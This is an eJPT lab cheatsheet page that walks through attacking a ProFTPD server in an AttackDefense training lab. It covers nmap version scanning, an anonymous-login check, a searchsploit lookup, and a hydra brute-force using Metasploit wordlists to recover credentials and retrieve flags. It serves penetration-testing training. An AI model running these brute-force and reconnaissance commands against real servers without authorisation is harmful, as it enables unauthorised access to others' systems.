---
id: "methodology/hostnetwork-penetration-testing-1-system-attack-linux-attacks-ftp-unix"
title: "eJPT: Ftp Unix"
module: "methodology"
tags: ["methodology", "hostnetwork-penetration-testing-1-system-attack-linux-attacks-ftp-unix"]
source: "ejpt"
author: "eJPT community cheatsheet (INE/eLearnSecurity derived)"
license: "unspecified (attribution preserved, private KB use)"
origin: "local:eJPT"
---

> **Source:** eJPT community cheatsheet (INE/eLearnSecurity derived) | **License:** unspecified (attribution preserved, private KB use) | **Origin:** local:eJPT
> Curated into the Third Brain Sec corpus for authorised security research.

# 🔬FTP

## Lab 1

>  🔬 [ProFTP Recon: Basics](https://attackdefense.com/challengedetails?cid=518)
>
>  - Target IP: `192.209.45.3`
>  - **Brute-force** of [ProFTP](http://www.proftpd.org/) server
>  - **Enumeration, nmap brute-force and flags** have been already covered in this [FTP Enum lab](../../../assessment-methodologies/3-enumeration/ftp-enum.md)

```bash
nmap -sV 192.209.45.3
```

```
21/tcp open  ftp  ProFTPD 1.3.5a
```

- Check anonymous login and inherent vulnerabilities

```bash
ftp 192.209.45.3
# anonymous login failed
```

```
ls -al /usr/share/nmap/scripts | grep ftp-*
```


```bash
searchsploit ProFTPD
# check exploits for the specific version
```

### Brute-Force

```bash
hydra -L /usr/share/metasploit-framework/data/wordlists/common_users.txt -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt 192.209.45.3 -t 4 ftp
```


- Try to connect with FTP and found credentials and retrieve every user's flag:

```bash
ftp 192.209.45.3
```

------
